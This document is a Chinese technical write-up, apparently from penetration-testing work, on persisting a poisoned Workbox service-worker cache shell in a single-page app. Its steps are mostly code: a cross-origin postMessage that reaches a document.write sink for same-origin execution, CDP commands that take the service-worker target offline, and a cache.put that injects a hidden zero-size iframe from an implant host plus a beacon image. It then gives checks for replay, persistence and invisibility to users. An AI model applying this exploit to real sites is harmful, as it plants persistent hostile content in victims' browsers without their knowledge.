# Workbox 单键壳缓存中毒的持久化（CDP 全量 offline + 静默 4s）

> 适用范围：Workbox 7 生成根 SW、导航壳只落 `spa-html-cache['/']`、策略 NetworkFirst 的 SPA。
> 本条修正「毒壳只能活 1~6 秒、不可持久」的旧结论：那是在**有在途重取请求**时成立的时序现象，不是缓存策略不可破。

## 1. 机制

- 根 SW（`/sw-runtime-*.js`，scope `/`）用 `createHandlerBoundToURL('/')` / NavigationRoute 把 `spa-html-cache` 的 `https://<host>/` 作为任意导航的离线回退。
- NetworkFirst：命中缓存前先发网络请求，**网络响应成功即 `cache.put` 覆盖该键**。
- 所以验证者 `cache.put` 之后，任何**已经在飞**的重取请求（SPA 路由切换、prefetch、service-iframe 导航）落地时都会用干净壳覆盖毒壳。
- `Network.emulateNetworkConditions` 的 page 级调用只影响该页；**SW 自己的 fetch 不受控**，必须 attach 到 `type=service_worker` 的 target 下发。

## 2. 判据表（实测）

| 场景 | 结果 |
|---|---|
| 不 offline，put 后 3s | 被冲回干净壳 |
| 仅 page 级 offline | SW 仍重取，被冲回 |
| SW target offline，无静默，put 后 <1s | 仍被冲回（在途请求落地） |
| **SW target offline + 静默 4s + 单次 put** | **10s 密采零覆盖，持久** |
| 静默 4s 后写 54B marker（f1 对照） | 8s 观察 marker_survived=true |
| offline 早于 put 但未静默（qtyl001 e1 对照） | 仍 <1s 被覆盖（在途响应落地） |

结论：覆盖源是**在途请求响应**，不是 offline 失效。断网不会取消在途请求，只会阻止新请求。

## 3. 复现步骤

### 3.1 基线与探测

```
GET https://<TARGET>/                       # 200；确认无 CSP
浏览器内：
  navigator.serviceWorker.getRegistrations()                # scope=/，state=activated
  caches.keys()                                             # 典型 manifest/scripts/stylesheets/spa-html-cache
  caches.open('spa-html-cache').keys()                      # 只应有一个键 https://<TARGET>/
  caches.open('spa-html-cache').then(c=>c.match('/')).then(r=>r.text())
```

记录原壳 `len` 与 `sha256`（示例：345092 / b27baa97…），并 grep 注入标记应为 0。

### 3.2 取得同源执行（本例原语）

跨源可控页执行：

```js
w = window.open('https://<TARGET>/home/event');
w.postMessage(JSON.stringify({
  eventType:'onBroadcast', type:'openUrlByIframe',
  payload:{type:'openUrlByIframe',
    url:'https://<TARGET>/home/service-iframe?url='+encodeURIComponent('https://<TARGET>/pages/game/index.html?keyType=html&storageKey=web__lobby__persisted__statistic')+'&currency='+encodeURIComponent('...')}
}), '*');
```

`/pages/game/index.html` 的 sink 会 `document.write`，在该 frame 内拿到 `window.__gate={ran:1,host:'<TARGET>'}` 即同源执行成立。
注意：url 参数里的 payload **不能含双引号 / 反斜杠 / `&`**。

### 3.3 全量 offline + 静默

```js
// Playwright: br.new_browser_cdp_session()
{method:'Target.setDiscoverTargets', params:{discover:true}}
// 对 type=page / service_worker / shared_worker / worker 的每个 targetId：
{method:'Target.attachToTarget', params:{targetId, flatten:false}}
{method:'Target.sendMessageToTarget', params:{sessionId, message:JSON.stringify({id:1, method:'Network.enable'})}}
{method:'Target.sendMessageToTarget', params:{sessionId, message:JSON.stringify({id:2, method:'Network.emulateNetworkConditions',
  params:{offline:true, latency:0, downloadThroughput:-1, uploadThroughput:-1}})}}
```

回执形如 `offline_all ok`：6 page + 1 service_worker + 6 worker。
随后**静默 ≥4s**（实测 4s 足够；静默期间每 200ms 采样 `caches.match('/')` 应恒等于原壳长度）。

### 3.4 写入毒壳（payload 零双引号、零反斜杠）

id 用 `String.fromCharCode` 构造，避免在 URL/JSON 里的转义地狱：

```js
caches.open('spa-html-cache')
  .then(c => c.match('/'))
  .then(r => r.text())
  .then(t => {
    t = t.replace('<script nomodule',
      '<iframe id=' + String.fromCharCode(95,95,99,50,102,114,97,109,101)
      + ' src="https://<IMPLANT_HOST>/s/<ID>"'
      + ' style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>'
      + '<script>new Image().src="https://<BEACON_HOST>/px.gif"</script>'
      + '<script nomodule');
    return c.put('/', new Response(t, {status:200, headers:{'Content-Type':'text/html; charset=utf-8'}}));
  });
```

- 插入点选 `<script nomodule` 之前（比追加到 `</body>` 之前更早生效）。
- 只写 `Content-Type`（Workbox 回放的是缓存 Response 的头，越干净越好；原壳的 CSP 头若被保留会拦 payload）。
- 回读判据：`len` 增加 = payload 字节数（示例 345092 → 345295，delta 203），标记 hex `5f5f63326672616d65` 计数 1，anchor `nomodule`。

### 3.5 回放验证（决定性）

保持 SW offline，导航一个**不存在的同源无点路径**：

```
GET https://<TARGET>/__nx_<ts>        # 例 /__nx_1794423275_g1
```

期望：`200`、`fromServiceWorker: true`、`content-type: text/html; charset=utf-8`、字节数 = 毒壳、sha256 与写入后一致。
DOM 断言：`document.querySelectorAll('[id=...]')` 的 `offsetW/H=0`、`position=fixed`、`rect={x:-1000,y:900,w:0,h:0}`、`scrollHeight/Width` 前后不变（用户无感）。

### 3.6 持久性验证

写后 10s 内每 200ms 采样 `caches.match('/')` 的长度：应得**单值**（如 `cache_timeline_lens=[345295]`），零覆盖。这说明毒壳不只是"一次加载窗口"。

## 4. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| put 后 1s 内回原样 | 有在途 NetworkFirst 重取 | 全量 offline 后**再静默 4s**，然后才 put |
| page offline 无效 | SW 是独立 target，page 级 offline 不约束它 | attach 到 `service_worker` target 下发 |
| 回放拿到 404/308 明文 | 网络侧对该路径有兜底响应，Workbox 视为"网络成功"直接透传 | 必须离线/网络失败时才回退缓存 |
| 回放 200 但不是毒壳 | 壳被冲回，或按 Path 路由分了别的缓存桶 | 读 `caches.match('/')` 比对 len/sha256，别只看页面能打开 |
| 页面仍正常但 iframe 不在 | 注入位置破坏 SPA 启动 / 原壳 CSP 头 | 改插入点、构造 Response 时只留 content-type |
| 信标计数为 0 | `http://` 信标在 HTTPS 页被 mixed-content 阻断 | 用 https 信标或同源上报（`fetch('/api/...')` + 服务端日志） |
| 换 host 失效 | `www.` / 裸域 / http / https 属不同 origin | 按实际被访问的 origin 各做一份 |

## 5. 真实受害者侧的等价条件

用户断网、弱网（飞行模式、地铁、限速）时 SW 同样拿不到合法壳，在途请求也会超时——毒壳窗口自然打开。这在真实场景里不依赖 CDP，只是验证者要用 CDP 把"断网 + 无在途"这个状态稳定复现出来。

## 6. 恢复

```js
const c = await caches.open('spa-html-cache');
await c.put('/', new Response(ORIGINAL_HTML, {headers:{'content-type':'text/html'}}));
// 或 caches.delete('spa-html-cache')，再联网加载一次让 SW 重新填充
```

核对：字节数回到原值、sha256 与备份一致、注入标记计数 0。